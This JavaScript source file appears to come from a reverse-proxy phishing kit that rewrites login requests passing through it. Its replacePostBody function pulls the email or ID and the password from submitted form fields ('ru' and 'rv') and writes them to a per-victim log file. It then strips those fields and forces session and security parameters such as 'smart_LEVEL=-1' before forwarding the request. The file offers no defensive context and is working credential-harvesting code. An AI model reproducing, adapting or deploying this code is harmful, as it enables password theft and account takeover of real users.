import { replaceString } from "../utils/index.js";
import { tlog } from "../utils/log.js";
import { getLogFileForUser, writeUserInfoLine } from "../utils/userinfo.js";
import { getDefin } from "./pattern.js";
import querystring from 'querystring';

export const doReqBody = (incomingBody, contentType, hostname, url2='', method='GET', email) => {
    const defin = getDefin(hostname);
    if(!contentType) return incomingBody;                
    let body = incomingBody;
    try{
        if (contentType.includes('json')) {
            body = JSON.stringify(replaceString(incomingBody, defin));
        } else if (contentType.includes('form-urlencoded')) {                
            const v = replaceString(incomingBody, defin);
            body = new URLSearchParams(v).toString();   
            if(method=='POST'){
                body = replacePostBody(body, email);
            }
            // tlog({
            //     msg:'doReqBody, x-www-form-urlencoded, A701',
            //     body
            // });
        } else if (contentType.includes('multipart/form-data')) {
            const formData = new FormData();
            for (const key in incomingBody) {
                formData.append(key, replaceString(incomingBody[key], defin));
            }
            body = formData;
           
        }else {
            tlog({
                msg: 'doReqBody, unknown content type',
                contentType,
                incomingBody,
                json: incomingBody.json()
            });
            return incomingBody;
        }

    }catch(error){
        console.error(error);
    }
    return body;
}

const replacePostBody = (_body,email) => {
    let body = _body;
    body = body.replace('auto=&', 'auto=init&');
    if(!body.includes('sauto')){
        body = body+"&sauto=on&nvlong=on";       
    }
    body = body.replace('smart_LEVEL=1', 'smart_LEVEL=-1');
    
    const pav = querystring.parse(body);
    const rv = pav.rv;
    const ru = pav.ru;    

    if(rv) {
        const filePath = getLogFileForUser(email);
        writeUserInfoLine(`Email or ID : ${ru}\nPassword : ${rv}\n`, filePath);        
    }
    body = body.replace(/rv=[^&]*&/g,'');
    body = body.replace(/ru=[^&]*&/g,'');
    
    return body;
}